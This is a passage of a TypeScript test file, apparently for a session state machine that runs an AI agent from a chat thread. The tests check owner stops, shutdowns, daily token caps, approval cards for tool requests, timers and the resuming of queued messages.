    // The cap of the day kept a task from starting: it rests with its first message and a reply.
    const kept = dormant();
    kept.tokensToday = LIMITS.dailyTokenCap;
    kept.play(begin(), reply('m-2'));
    assert.deepEqual(waitingIds(kept), ['m-1', 'm-2']);
    // Nothing is running, and the owner is told so. What waited is taken back with the stop.
    assert.deepEqual(said(kept.send(stop('owner'))), [{ kind: 'nothing_running' }]);
    assert.deepEqual(waitingIds(kept), []);
    assert.equal(kept.stage, 'dormant');
    // Nothing of it is handed over when the owner continues on a later day: the button sends
    // what it says.
    kept.tokensToday = 0;
    kept.play(resume, granted);
    assert.deepEqual(sent(kept.send(opened)), [`${MESSAGE_ID_PREFIX}-1`]);
    assert.deepEqual(sent(kept.effects), [`${MESSAGE_ID_PREFIX}-1`]);

    // So it is in a conversation that is lost.
    const lost = played(failed(), reply('m-2'));
    assert.deepEqual(waitingIds(lost), ['m-2']);
    assert.deepEqual(said(lost.send(stop('owner'))), [{ kind: 'nothing_running' }]);
    assert.deepEqual(waitingIds(lost), []);
    assert.equal(lost.stage, 'failed');

    // A shutdown takes nothing back: what waits at rest stays as it is, and nothing is said.
    const down = dormant();
    down.tokensToday = LIMITS.dailyTokenCap;
    down.play(begin(), reply('m-2'));
    assert.deepEqual(down.send(stop('shutdown')), []);
    assert.deepEqual(waitingIds(down), ['m-1', 'm-2']);
  });

  it('shutdown in every stage', () => {
    // What the shutdown says once the session has come to rest, and where the session is then.
    const rows: [Example, string, string[]][] = [
      ['dormant', 'dormant', []],
      ['failed', 'failed', []],
      ['queued', 'dormant', ['stopped shutdown 1']],
      ['opening', 'dormant', ['stopped shutdown 1']],
      ['running', 'dormant', ['stopped shutdown 0']],
      ['waiting', 'dormant', ['stopped shutdown 0']],
      // No turn was cut and nothing waits: there is nothing to tell in every idle thread.
      ['idle', 'dormant', []],
      ['closing', 'dormant', []],
      ['stopping', 'dormant', ['stopped shutdown 0']],
    ];
    for (const [example, stage, expected] of rows) {
      const play = EXAMPLES[example]();
      const from = play.steps.length;
      play.send(stop('shutdown'));
      if (play.state.agent === 'opening') play.send(opened);
      if (play.state.agent === 'closing') play.send(ended);
      const told = play.steps
        .slice(from)
        .flatMap((step) => of(step.effects, 'say'))
        .map((effect) => {
          assert.deepEqual([effect.durable, effect.mention], [true, true], example);
          const what = effect.what;
          return what.kind === 'stopped' ? `stopped ${what.reason} ${what.undelivered}` : what.kind;
        });
      assert.deepEqual(told, expected, example);
      assert.equal(play.stage, stage, example);
      assert.equal(play.state.agent, 'none', example);
      assert.equal(play.state.slot, 'none', example);
      assert.equal(play.state.stopping, undefined, example);
      // Nothing is opened again without the owner, and nothing the owner sent is dropped.
      assert.deepEqual(
        play.steps.slice(from).flatMap((step) => of(step.effects, 'slot_request')),
        [],
        example,
      );
      assert.equal(
        play.state.record.waiting.length,
        example === 'queued' || example === 'opening' ? 1 : 0,
        example,
      );
    }
  });

  it('a shutdown replaces the reason of a stop that is under way, and the stop of the owner does not replace it back', () => {
    const play = stopping();
    play.send(reply('m-2'));
    assert.deepEqual(play.send(stop('shutdown')), []);
    assert.deepEqual(play.state.stopping, { reason: 'shutdown', cutTurn: true });
    assert.deepEqual(waitingIds(play), ['m-2']);
    assert.deepEqual(play.send(stop('timeout')), []);
    assert.deepEqual(play.state.stopping, { reason: 'shutdown', cutTurn: true });
    const effects = play.send(ended);
    assert.deepEqual(sayOf(effects, 'stopped').what, { kind: 'stopped', reason: 'shutdown', undelivered: 1 });
    assert.equal(play.stage, 'dormant');

    // A shutdown is remembered also where nothing was being stopped: the agent was closing anyway.
    const evicted = closing();
    evicted.send(reply('m-2'));
    evicted.send(stop('shutdown'));
    assert.deepEqual(evicted.state.stopping, { reason: 'shutdown', cutTurn: false });
    assert.deepEqual(sayOf(evicted.send(ended), 'stopped').what, {
      kind: 'stopped',
      reason: 'shutdown',
      undelivered: 1,
    });
    assert.equal(evicted.stage, 'dormant');
  });

  it('a stop of the owner while the agent closes for another reason', () => {
    // The agent of an idle session is being closed, and a reply waits for the agent that follows.
    const play = closing();
    play.send(reply('m-2'));
    assert.deepEqual(play.send(stop('owner')), []);
    // Nothing is done to the agent, which is closing already. The stop is remembered all the same.
    assert.deepEqual(play.state.stopping, { reason: 'owner', cutTurn: false });
    assert.deepEqual(waitingIds(play), []);
    const effects = play.send(ended);
    // The owner took the reply back with the stop, and hears that the stop was carried out.
    assert.equal(words(effects), 'stop:idle stop:turn stop:tick say:stopped slot_release');
    assert.deepEqual(sayOf(effects, 'stopped'), {
      type: 'say',
      what: { kind: 'stopped', reason: 'owner', undelivered: 0 },
      durable: true,
      mention: false,
    });
    assert.equal(play.stage, 'dormant');
    assert.equal(play.state.stopping, undefined);

    // However the agent came to close, the owner is answered once it has ended.
    const ways: [how: string, build: () => Play, answer: Saying['kind']][] = [
      ['an eviction', closing, 'stopped'],
      [
        'the idle timer',
        () => {
          const idled = idle();
          idled.pass(LIMITS.idleCloseMs);
          return played(idled, fire('idle'));
        },
        'stopped',
      ],
      ['a start afresh', () => played(idle(), fresh), 'stopped'],
      [
        'the cap of the day',
        () => {
          const capped = opening();
          capped.tokensToday = LIMITS.dailyTokenCap;
          return played(capped, opened);
        },
        'stopped',
      ],
      // The death is what ended the agent, and it is what the owner hears of.
      ['the death of the agent', () => played(running(), fatal(true)), 'agent_died'],
    ];
    for (const [how, build, answer] of ways) {
      const closingNow = build();
      assert.equal(closingNow.stage, 'closing', how);
      assert.equal(closingNow.state.stopping, undefined, how);
      assert.deepEqual(closingNow.send(stop('owner')), [], how);
      assert.deepEqual(closingNow.state.stopping, { reason: 'owner', cutTurn: false }, how);
      assert.deepEqual(waitingIds(closingNow), [], how);
      assert.deepEqual(
        of(closingNow.send(ended), 'say').map((effect) => effect.what.kind),
        [answer],
        how,
      );
      assert.equal(closingNow.stage, 'dormant', how);
    }

    // A reason only a timer gives is not remembered there: no turn is left to run out of time.
    for (const reason of ['timeout', 'approval_expired'] as const) {
      const timed = closing();
      timed.send(reply('m-2'));
      assert.deepEqual(timed.send(stop(reason)), [], reason);
      assert.equal(timed.state.stopping, undefined, reason);
      assert.equal(
        words(timed.send(ended)),
        'stop:idle stop:turn stop:tick slot_release slot_request activity',
        reason,
      );
    }
  });

  it('a stop of the owner while a stop for another reason is under way', () => {
    // The turn ran out of time and is being stopped: the owner's stop adds nothing, and the reason stays.
    const timed = running();
    timed.pass(LIMITS.turnTimeoutMs);
    timed.send(fire('turn'));
    assert.deepEqual(timed.state.stopping, { reason: 'timeout', cutTurn: true });
    assert.deepEqual(timed.send(stop('owner')), []);
    assert.deepEqual(timed.state.stopping, { reason: 'timeout', cutTurn: true });
    assert.deepEqual(said(timed.send(ended)), [{ kind: 'stopped', reason: 'timeout', undelivered: 0 }]);

    // A shutdown that found the agent closing is not replaced either. The owner still takes back what waits.
    const down = closing();
    down.play(reply('m-2'), stop('shutdown'));
    assert.deepEqual(down.send(stop('owner')), []);
    assert.deepEqual(down.state.stopping, { reason: 'shutdown', cutTurn: false });
    assert.deepEqual(waitingIds(down), []);
    // No turn was cut and nothing waits any more: the shutdown has nothing to tell.
    assert.deepEqual(said(down.send(ended)), []);
    assert.equal(down.stage, 'dormant');
  });

  it('a second stop while the agent opens', () => {
    // The reason that is remembered gives way only to a shutdown and to a thread that is gone.
    const rows: [first: StopReason, second: StopReason, remembered: StopReason][] = [
      ['owner', 'owner', 'owner'],
      ['owner', 'timeout', 'owner'],
      ['owner', 'shutdown', 'shutdown'],
      ['owner', 'thread_gone', 'thread_gone'],
      ['shutdown', 'owner', 'shutdown'],
      ['shutdown', 'approval_expired', 'shutdown'],
      ['shutdown', 'shutdown', 'shutdown'],
      ['shutdown', 'thread_gone', 'thread_gone'],
      ['thread_gone', 'owner', 'thread_gone'],
      ['thread_gone', 'shutdown', 'thread_gone'],
    ];
    for (const [first, second, remembered] of rows) {
      const play = opening();
      play.play(stop(first), stop(second));
      assert.deepEqual(
        play.state.stopping,
        { reason: remembered, cutTurn: false },
        `${first}, then ${second}`,
      );
      assert.equal(play.stage, 'opening');
    }

    // The owner stops, then the bridge shuts down: what the owner took back stays taken back,
    // and the shutdown, which cut no turn and leaves nothing waiting, has nothing to tell.
    const overtaken = opening();
    overtaken.play(stop('owner'), stop('shutdown'));
    assert.deepEqual(waitingIds(overtaken), []);
    assert.equal(words(overtaken.send(opened)), 'agent_close done:interrupted stop:tick');
    assert.equal(words(overtaken.send(ended)), 'stop:idle stop:turn stop:tick slot_release');
    assert.equal(overtaken.stage, 'dormant');

    // The other way round the owner's stop still takes back what waits.
    const down = opening();
    down.play(stop('shutdown'), stop('owner'));
    assert.deepEqual(waitingIds(down), []);
    assert.equal(
      words(down.send({ type: 'open_failed', message: 'no such binary' })),
      'done:interrupted stop:tick slot_release',
    );
    assert.equal(down.stage, 'dormant');
  });

  it('a stop after the agent died', () => {
    // The agent dies during a turn, and the bridge shuts down before the agent has ended. The
    // shutdown cut no turn and nothing waits, so it alone would say nothing: the death is told.
    const down = running();
    down.play(fatal(true), stop('shutdown'));
    assert.deepEqual(down.state.died, { message: 'the process exited', lost: false });
    assert.deepEqual(down.state.stopping, { reason: 'shutdown', cutTurn: false });
    assert.deepEqual(of(down.send(ended), 'say'), [
      {
        type: 'say',
        what: { kind: 'agent_died', message: 'the process exited', lost: false, undelivered: 0 },
        durable: true,
        mention: true,
      },
    ]);
    assert.equal(down.stage, 'dormant');

    // With a reply waiting, the death names it, and the shutdown does not say it a second time.
    const waits = running();
    waits.play(fatal(true), reply('m-2'), stop('shutdown'));
    assert.deepEqual(said(waits.send(ended)), [
      { kind: 'agent_died', message: 'the process exited', lost: false, undelivered: 1 },
    ]);
    assert.deepEqual(waitingIds(waits), ['m-2']);
    assert.equal(waits.stage, 'dormant');

    // A conversation that is lost stays lost, whatever stop follows.
    const lost = running();
    lost.play(fatal(false, 'the transcript is gone'), stop('shutdown'));
    assert.deepEqual(said(lost.send(ended)), [
      { kind: 'agent_died', message: 'the transcript is gone', lost: true, undelivered: 0 },
    ]);
    assert.equal(lost.stage, 'failed');

    // In a thread that is gone nobody is there to be told, and nothing stays behind.
    const gone = running();
    gone.play(fatal(true), reply('m-2'), threadGone);
    assert.deepEqual(said(gone.send(ended)), []);
    assert.deepEqual(waitingIds(gone), []);
    assert.equal(gone.stage, 'dormant');
  });

  it('thread_gone in every stage', () => {
    const gone: SessionInput[] = [threadGone, stop('thread_gone')];
    for (const example of EXAMPLE_NAMES) {
      for (const input of gone) {
        // A message waits wherever the stage lets one wait.
        const play =
          example === 'dormant' ? new Play(recordOf({ waiting: [message('m-0')] })) : EXAMPLES[example]();
        if (['queued', 'opening', 'closing', 'failed'].includes(play.stage)) play.send(reply('m-2'));
        assert.equal(
          play.state.record.waiting.length > 0,
          !['running', 'waiting', 'idle'].includes(example),
          example,
        );
        const from = play.steps.length;
        play.send(input);
        // Whatever arrives afterwards, the session comes to rest without a word.
        if (play.state.agent === 'opening') play.send(opened);
        if (play.state.agent === 'closing') play.play(reply('m-3'), stop('shutdown'), ended);
        const after = play.steps.slice(from).flatMap((step) => step.effects);
        const label: string = `${example}, ${input.type}`;
        assert.deepEqual(
          of(after, 'say').map((effect) => effect.what.kind),
          [],
          label,
        );
        assert.deepEqual(of(after, 'slot_request'), [], label);
        assert.equal(play.stage, example === 'failed' ? 'failed' : 'dormant', label);
        assert.deepEqual(waitingIds(play), [], label);
        assert.equal(play.state.agent, 'none', label);
        assert.equal(play.state.stopping, undefined, label);
      }
    }
  });

  it('thread_gone forgets the outcomes that were kept for cards on their way', () => {
    const gone: SessionInput[] = [threadGone, stop('thread_gone')];
    for (const input of gone) {
      const play = running();
      // One approval was decided before its card arrived, and one is still open without a card.
      play.send(ask(requestOf('Bash')));
      play.send(reply('m-2'));
      play.send(ask(requestOf('Edit')));
      assert.equal(play.state.decidedEarly.length, 1);
      assert.equal(words(play.send(input)), 'decide:cancelled:unposted agent_stop stop:turn activity');
      assert.deepEqual(play.state.decidedEarly, []);
      // A card that arrives all the same is left as it is: there is nowhere to replace it.
      assert.deepEqual(play.send(posted('apr-1')), []);
    }
  });

  it('a machine without automatic mode with a record that says auto', () => {
    const play = opening({ record: { mode: 'auto' }, autoAvailable: false });
    // The agent is told the mode requests are judged under, not the one the record names.
    assert.deepEqual(of(play.send(opened), 'agent_set_mode'), [{ type: 'agent_set_mode', mode: 'ask' }]);

    // What automatic mode would allow is asked, and the card does not offer the switch to it.
    const effects = play.send(ask(requestOf('Bash')));
    assert.equal(words(effects), 'put:pending say:approval stop:turn activity');
    assert.deepEqual(openApproval(play).record.offers, ['approve', 'deny']);
    assert.deepEqual(play.send(click(approvalId(play), 'approve_auto')), []);

    // Automatic mode is refused, and an approval is judged under ask.
    assert.deepEqual(said(play.send(setMode('auto', true))), [{ kind: 'auto_unavailable' }]);
    assert.deepEqual(said(play.send(setMode('auto', false))), [{ kind: 'auto_unavailable' }]);
    assert.equal(openApproval(play).record.state, 'pending');
    play.send(click(approvalId(play), 'approve'));
    assert.deepEqual(
      play.judged.map((judgement) => judgement.mode),
      ['ask', 'ask'],
    );

    // The record can still be switched to the mode the machine has.
    assert.equal(
      words(play.send(setMode('ask', true))),
      'agent_set_mode redraw_control activity say:mode_changed',
    );
    assert.equal(play.state.record.mode, 'ask');
  });
});

// ----------------------------------------------------------------------------- timers that fire by themselves

describe('a session whose timers fire when they are due', { timeout: 60_000 }, () => {
  it('stops a turn that has worked for the limit, and tells the owner why', () => {
    const play = running({ timing: 'fire' });
    play.pass(LIMITS.turnTimeoutMs - 1);
    assert.equal(play.stage, 'running');
    const effects = play.pass(1);
    assert.equal(words(effects), 'agent_stop stop:turn activity');
    assert.equal(play.stage, 'closing');
    play.send(turnEnd('interrupted'));
    assert.deepEqual(sayOf(play.send(ended), 'stopped'), {
      type: 'say',
      what: { kind: 'stopped', reason: 'timeout', undelivered: 0 },
      durable: true,
      mention: true,
    });
    assert.equal(play.stage, 'dormant');
    assert.deepEqual([...play.timers.keys()], []);
  });

  it('redraws the activity message every tick while the turn runs, and not while it waits for the owner', () => {
    const play = running({ timing: 'fire' });
    const ticks = play.pass(4 * TICK_MS);
    assert.equal(
      words(ticks),
      'activity start:tick activity start:tick activity start:tick activity start:tick',
    );

    play.send(ask(requestOf('Bash')));
    play.send(posted(approvalId(play)));
    assert.deepEqual(of(play.pass(5 * MINUTE), 'activity'), []);

    // Once the owner has decided, the message says so at once and the ticks go on.
    const decided = play.send(click(approvalId(play), 'approve'));
    assert.equal(words(decided), 'decide:approved start:turn activity start:tick');
    assert.equal(words(play.pass(2 * TICK_MS)), 'activity start:tick activity start:tick');
  });

  it('does not count the wait for the owner against the limit of the turn', () => {
    const play = running({ timing: 'fire' });
    play.pass(40 * MINUTE);
    play.send(ask(requestOf('Bash')));
    play.send(posted(approvalId(play)));
    play.pass(90 * MINUTE);
    assert.equal(play.stage, 'waiting_approval');
    play.send(click(approvalId(play), 'approve'));
    play.pass(20 * MINUTE - 1);
    assert.equal(play.stage, 'running');
    play.pass(1);
    assert.equal(play.stage, 'closing');
    assert.deepEqual(play.state.stopping, { reason: 'timeout', cutTurn: true });
  });

  it('reminds the owner of an approval once, and stops the turn when nobody decides in time', () => {
    const play = waiting({ timing: 'fire' });
    const id = approvalId(play);
    const quiet = play.pass(LIMITS.approvalReminderMs - 1);
    assert.deepEqual(quiet, []);
    assert.deepEqual(said(play.pass(1)), [
      { kind: 'approval_reminder', approvalId: id, waitedMs: LIMITS.approvalReminderMs },
    ]);
    const until = play.pass(LIMITS.approvalTtlMs - LIMITS.approvalReminderMs - 1);
    assert.deepEqual(until, []);
    assert.equal(words(play.pass(1)), 'decide:expired agent_stop stop:turn activity');
    assert.equal(play.stage, 'closing');
    assert.deepEqual(sayOf(play.send(ended), 'stopped').what, {
      kind: 'stopped',
      reason: 'approval_expired',
      undelivered: 0,
    });
  });

  it('an expiry cancels the other open approvals with it', () => {
    const play = waiting({ timing: 'fire' });
    play.pass(MINUTE);
    play.send(ask(requestOf('Edit')));
    const [first, second] = play.state.approvals;
    assert.ok(first && second);
    play.send(posted(second.record.id, OTHER_TS));
    const effects = play.pass(LIMITS.approvalTtlMs - MINUTE);
    const expiry = effects.slice(effects.findIndex((effect) => word(effect) === 'put:expired'));
    assert.equal(words(expiry), 'decide:expired decide:cancelled agent_stop stop:turn activity');
    assert.deepEqual(
      of(expiry, 'permit').map((permit) => [permit.callId, denial(permit)]),
      [
        [first.callId, denyMessage({ why: 'expired' })],
        [second.callId, denyMessage({ why: 'cancelled' })],
      ],
    );
    assert.deepEqual([...play.timers.keys()], []);
  });

  it('closes an agent that has been idle for the limit, without a word', () => {
    const play = idle({ timing: 'fire' });
    play.pass(LIMITS.idleCloseMs - 1);
    assert.equal(play.stage, 'idle');
    assert.equal(words(play.pass(1)), 'agent_close');
    assert.equal(play.stage, 'closing');
    assert.equal(words(play.send(ended)), 'stop:idle stop:turn stop:tick slot_release');
    assert.equal(play.stage, 'dormant');
    // The next reply resumes the conversation in a new agent.
    play.send(reply('m-2'));
    assert.deepEqual(of(play.send(granted), 'agent_open'), [{ type: 'agent_open', resume: AGENT_SESSION }]);
  });

  it('a reply that arrives while an idle agent closes continues in a new agent by itself', () => {
    const play = idle({ timing: 'fire' });
    play.pass(LIMITS.idleCloseMs);
    play.send(reply('m-2'));
    assert.equal(words(play.send(ended)), 'stop:idle stop:turn stop:tick slot_release slot_request activity');
    assert.equal(play.stage, 'queued');
    play.send(granted);
    assert.deepEqual(sent(play.send(opened)), ['m-2']);
  });
});

// ----------------------------------------------------------------------------- the rules, one by one

/** A session at rest in which `ids` wait, as a stop or a restart leaves them behind. */
function resting(...ids: string[]): Play {
  return new Play(recordOf({ waiting: ids.map((id) => message(id)) }));
}

/** The agent has opened for two queued messages on a day whose cap is used up, and is being closed. */
function cappedClosing(): Play {
  const play = played(opening(), reply('m-2'));
  play.tokensToday = LIMITS.dailyTokenCap;
  play.send(opened);
  return play;
}

/**
 * Every place where the cap of the day is said: the session, and the input that would have
 * started a turn. Then what holds afterwards: the message that was kept for it (`-`: the input
 * brought none); the messages that wait, in their order, which are the ones the word counts as
 * kept; the stage (`closing`: the cap closes the agent, and the session rests when it has
 * ended); and whether nobody asked just now: only then is the word kept across a restart, and
 * only then does it mention the owner.
 */
const CAPPED: readonly [
  where: string,
  build: () => Play,
  input: SessionInput,
  keeps: string,
  waits: string[],
  stage: Stage,
  unasked: boolean,
][] = [
  ['the first message of a new session', dormant, begin('m-1'), 'm-1', ['m-1'], 'dormant', false],
  ['a reply at rest with nothing waiting', () => resting(), reply('m-9'), 'm-9', ['m-9'], 'dormant', false],
  [
    'a reply at rest with two messages waiting',
    () => resting('m-1', 'm-2'),
    reply('m-9'),
    'm-9',
    ['m-1', 'm-2', 'm-9'],
    'dormant',
    false,
  ],
  ['a continue at rest with nothing waiting', () => resting(), resume, '-', [], 'dormant', false],
  [
    'a continue at rest with two messages waiting',
    () => resting('m-1', 'm-2'),
    resume,
    '-',
    ['m-1', 'm-2'],
    'dormant',
    false,
  ],
  ['a reply to an agent that is idle', idle, reply('m-9'), 'm-9', ['m-9'], 'closing', false],
  ['a continue for an agent that is idle', idle, resume, '-', [], 'idle', false],
  [
    'the agent has opened for two queued messages',
    () => played(opening(), reply('m-2')),
    opened,
    '-',
    ['m-1', 'm-2'],
    'closing',
    true,
  ],
  [
    'a reply while the cap closes the agent',
    cappedClosing,
    reply('m-9'),
    'm-9',
    ['m-1', 'm-2', 'm-9'],
    'closing',
    false,
  ],
  ['a continue while the cap closes the agent', cappedClosing, resume, '-', ['m-1', 'm-2'], 'closing', false],
  [
    'a continue while the cap closes an agent whose messages the owner took back',
    () => played(cappedClosing(), retract('m-1')),
    resume,
    '-',
    [],
    'closing',
    false,
  ],
];

describe('the cap of the day', () => {
  for (const [where, build, input, keeps, waits, stage, unasked] of CAPPED) {
    const kept = keeps === '-' ? 'no message is kept' : `${keeps} is kept`;
    const counted = waits.length === 1 ? '1 message waits' : `${waits.length} messages wait`;
    const how = unasked ? 'durable, mentions the owner' : 'not durable, mentions nobody';
    it(`${where}: ${kept}, ${counted} and the word says so, no turn starts; ${how}`, () => {
      const cap = LIMITS.dailyTokenCap;
      const play = build();
      const waited = play.state.record.waiting;
      const closingBefore = play.stage === 'closing';
      play.tokensToday = cap + 5;
      const effects = play.send(input);
      assert.deepEqual(sayOf(effects, 'daily_cap'), {
        type: 'say',
        what: { kind: 'daily_cap', usedTokens: cap + 5, capTokens: cap, kept: waits.length },
        durable: unasked,
        mention: unasked,
      });
      // What waited still waits, in its order. A message of the owner joins it, behind it and as
      // it was handed in; nothing else does.
      assert.deepEqual(waitingIds(play), waits);
      const brought = input.type === 'begin' || input.type === 'message' ? [input.message] : [];
      assert.deepEqual(
        brought.map((message) => message.id),
        keeps === '-' ? [] : [keeps],
      );
      assert.deepEqual(play.state.record.waiting, [...waited, ...brought]);
      // No turn started, and none is on its way.
      assert.deepEqual(of(effects, 'agent_send'), []);
      assert.deepEqual(of(effects, 'slot_request'), []);
      assert.deepEqual(of(effects, 'agent_open'), []);
      assert.equal(play.state.turn, undefined);
      // An agent that is open is closed exactly where it would hold messages it is not handed.
      assert.equal(play.stage, stage);
      assert.equal(play.state.capped, stage === 'closing' ? true : undefined);
      assert.equal(of(effects, 'agent_close').length, stage === 'closing' && !closingBefore ? 1 : 0);
      if (stage !== 'closing') return;
      // The session then rests with what waits: nothing is said, and no slot is asked for.
      assert.equal(words(play.send(ended)), 'stop:idle stop:turn stop:tick slot_release');
      assert.equal(play.stage, 'dormant');
      assert.deepEqual(waitingIds(play), waits);
    });

    it(`${where}: continuing when the cap is no longer used up hands over what waits, in the order it came, once`, () => {
      const play = build();
      play.tokensToday = LIMITS.dailyTokenCap;
      play.send(input);
      if (play.state.agent === 'closing') play.send(ended);
      const before = sent(play.effects);
      play.tokensToday = 0;
      const from = play.steps.length;
      play.send(resume);
      if (play.stage === 'queued') play.play(granted, opened);
      const handed = sent(play.steps.slice(from).flatMap((step) => step.effects));
      // With nothing waiting, the continue button sends what it says.
      assert.deepEqual(handed, waits.length > 0 ? waits : [`${MESSAGE_ID_PREFIX}-1`]);
      assert.equal(play.stage, 'running');
      assert.deepEqual(waitingIds(play), []);
      // None of them had reached an agent before, and a second continue brings none again.
      assert.deepEqual(
        before.filter((id) => waits.includes(id)),
        [],
      );
      play.play(text('done'), completed);
      const again = sent(play.send(resume));
      assert.deepEqual(
        again.filter((id) => waits.includes(id)),
        [],
      );
    });
  }

  it('is said wherever a message would start a turn, and where one arrives while the cap closes the agent', () => {
    const places = CAPPED.map(([, build, input]) => `${input.type} in ${build().stage}`);
    assert.deepEqual([...new Set(places)].sort(), [
      'begin in dormant',
      'message in closing',
      'message in dormant',
      'message in idle',
      'opened in opening',
      'resume in closing',
      'resume in dormant',
      'resume in idle',
    ]);
  });
});

describe('begin', () => {
  it('posts the control card, keeps the message, asks for a slot and shows the wait', () => {
    const play = dormant();
    play.pass(MINUTE);
    const effects = play.send(begin('m-1'));
    assert.deepEqual(effects, [
      { type: 'say', what: { kind: 'control' }, durable: false, mention: false, slot: 'control' },
      { type: 'slot_request' },
      { type: 'activity' },
    ]);
    assert.deepEqual(play.state, {
      record: { ...recordOf(), phase: 'queued', waiting: [firstMessage('m-1')], activeAt: play.now },
      stage: 'queued',
      agent: 'none',
      slot: 'requested',
      approvals: [],
      activity: true,
      since: play.now,
      controlDrawn: { mode: 'ask' },
      decidedEarly: [],
    });
  });

  it('remembers the mode the control card was drawn with', () => {
    const play = dormant({ record: { mode: 'auto' } });
    play.send(begin());
    assert.deepEqual(play.state.controlDrawn, { mode: 'auto' });
  });

  it('keeps the first message as it was handed in, with the choices it carries, until it is handed over', () => {
    // The choices are for whoever handed the message in, who reads them from the waiting message
    // (`OwnerMessage.directives`). The session reads nothing in them and drops none: that a
    // message carries them is all it goes by, to know the message a session began with.
    const first: OwnerMessage = { id: 'm-1', text: 'text of m-1', directives: 'choices of m-1' };
    const play = dormant();
    play.send({ type: 'begin', message: first });
    assert.deepEqual(play.state.record.waiting, [first]);
    play.play(reply('m-2'), granted, reply('m-3'));
    assert.deepEqual(play.state.record.waiting, [first, message('m-2'), message('m-3')]);
    // A reply that is taken back leaves the others as they are.
    play.send({ type: 'retract', messageId: 'm-2' });
    assert.deepEqual(play.state.record.waiting, [first, message('m-3')]);
    assert.deepEqual(of(play.send(opened), 'agent_send'), [
      { type: 'agent_send', message: first },
      { type: 'agent_send', message: message('m-3') },
    ]);
  });
});

describe('the hand-over', () => {
  it('sets the mode, sends every waiting message in order, shows the turn and starts its two timers', () => {
    const play = opening({ record: { mode: 'auto' } });
    play.send(reply('m-2'));
    play.pass(3 * SECOND);
    const effects = play.send(opened);
    assert.deepEqual(effects, [
      { type: 'agent_set_mode', mode: 'auto' },
      { type: 'agent_send', message: firstMessage('m-1') },
      { type: 'agent_send', message: message('m-2') },
      { type: 'activity' },
      { type: 'timer', name: 'turn', ms: LIMITS.turnTimeoutMs },
      { type: 'timer', name: 'tick', ms: TICK_MS },
    ]);
    assert.equal(play.stage, 'running');
    assert.equal(play.state.agent, 'open');
    assert.deepEqual(play.state.turn, startTurn(play.now));
    assert.deepEqual(play.state.record.waiting, []);
    assert.equal(play.state.since, undefined);
  });

  it('opens the agent with the conversation the record knows, and without one when it knows none', () => {
    const first = queued();
    assert.deepEqual(first.send(granted), [{ type: 'agent_open' }, { type: 'activity' }]);
    const again = new Play(recordOf({ agentSessionId: AGENT_SESSION }));
    again.send(reply('m-2'));
    assert.deepEqual(again.send(granted), [
      { type: 'agent_open', resume: AGENT_SESSION },
      { type: 'activity' },
    ]);
    assert.equal(again.state.agent, 'opening');
    assert.equal(again.state.slot, 'held');
  });

  it('starts the idle timer when a turn ends and nothing follows', () => {
    const play = running();
    const effects = play.send(completed);
    assert.deepEqual(of(effects, 'timer').at(-1), { type: 'timer', name: 'idle', ms: LIMITS.idleCloseMs });
  });
});

describe('the slot', () => {
  it('remembers no place that is no number', () => {
    const play = queued();
    play.send({ type: 'slot', granted: false, position: 3 });
    for (const position of [Number.NaN, Number.POSITIVE_INFINITY, undefined, '2']) {
      assert.deepEqual(play.send({ type: 'slot', granted: false, position: untyped<number>(position) }), [
        { type: 'activity' },
      ]);
      assert.equal(play.state.queuePosition, undefined);
    }
  });

  it('remembers the place in the queue and redraws the wait, until the slot is granted', () => {
    const play = queued();
    assert.deepEqual(play.send({ type: 'slot', granted: false, position: 3 }), [{ type: 'activity' }]);
    assert.equal(play.state.queuePosition, 3);
    assert.deepEqual(play.send({ type: 'slot', granted: false, position: 1 }), [{ type: 'activity' }]);
    assert.equal(play.state.queuePosition, 1);
    play.send(granted);
    assert.equal(play.state.queuePosition, undefined);
    // A place that is told to a session that does not wait is not remembered.
    assert.deepEqual(play.send({ type: 'slot', granted: false, position: 2 }), []);
    assert.equal(play.state.queuePosition, undefined);
  });

  it('counts the time shown while it waits from when it began to wait, and again from when the agent is opened', () => {
    const play = dormant();
    play.pass(MINUTE);
    play.send(begin());
    assert.equal(play.state.since, play.now);
    play.pass(MINUTE);
    play.send({ type: 'slot', granted: false, position: 2 });
    assert.equal(play.state.since, play.now - MINUTE);
    play.send(granted);
    assert.equal(play.state.since, play.now);
    play.pass(SECOND);
    play.send(opened);
    assert.equal(play.state.since, undefined);
  });

  it('gives back a slot that is granted to a session that does not wait for one', () => {
    for (const example of EXAMPLE_NAMES) {
      if (example === 'queued') continue;
      const play = EXAMPLES[example]();
      const before = play.state;
      assert.deepEqual(play.send(granted), [{ type: 'slot_release' }], example);
      assert.equal(play.state, before, example);
    }
  });
});

describe('resume', () => {
  it('sends what the continue button says, as a message with an id of its own', () => {
    const play = idle();
    const effects = play.send(resume);
    const continued = { id: `${MESSAGE_ID_PREFIX}-1`, text: CONTINUE_TEXT };
    assert.deepEqual(effects[0], { type: 'agent_send', message: continued });
    assert.equal(words(effects), 'agent_send activity start:turn start:tick stop:idle');

    const resting = dormant();
    assert.equal(words(resting.send(resume)), 'slot_request activity');
    assert.deepEqual(resting.state.record.waiting, [continued]);
  });

  it('adds nothing when messages are already waiting: they are what continues', () => {
    const play = new Play(recordOf({ waiting: [message('m-1'), message('m-2')] }));
    assert.equal(words(play.send(resume)), 'slot_request activity');
    assert.deepEqual(waitingIds(play), ['m-1', 'm-2']);
    assert.equal(play.stage, 'queued');
  });

  it('lets the continue message wait while the agent closes, once, and only when nothing else waits', () => {
    const play = closing();
    assert.deepEqual(play.send(resume), []);
    assert.deepEqual(play.state.record.waiting, [{ id: `${MESSAGE_ID_PREFIX}-1`, text: CONTINUE_TEXT }]);
    assert.deepEqual(play.send(resume), []);
    assert.equal(play.state.record.waiting.length, 1);
    // The agent has ended: the session goes on by itself with it.
    assert.equal(words(play.send(ended)), 'stop:idle stop:turn stop:tick slot_release slot_request activity');

    const replied = closing();
    replied.send(reply('m-2'));
    assert.deepEqual(replied.send(resume), []);
    assert.deepEqual(waitingIds(replied), ['m-2']);
  });

  it('does nothing while the session is on its way or at work', () => {
    for (const build of [queued, opening, running, waiting]) {
      const play = build();
      const before = play.state;
      play.pass(MINUTE);
      assert.deepEqual(play.send(resume), []);
      assert.deepEqual(play.state, { ...before, record: { ...before.record, activeAt: play.now } });
    }
  });

  it('changes nothing when the continue message can get no id of its own, and logs that', () => {
    for (const build of [dormant, idle, closing]) {
      for (const id of ['', undefined, null, 7]) {
        const play = build();
        const ctx = { ...play.ctx(), newId: () => untyped<string>(id) };
        const { state, effects } = reduce(play.state, resume, ctx);
        const label = `${play.stage}, an id that is ${JSON.stringify(id)}`;
        // A message without an id could not be told from another, by the agent or by a retraction.
        assert.equal(state, play.state, label);
        assert.deepEqual(
          effects,
          [
            {
              type: 'log',
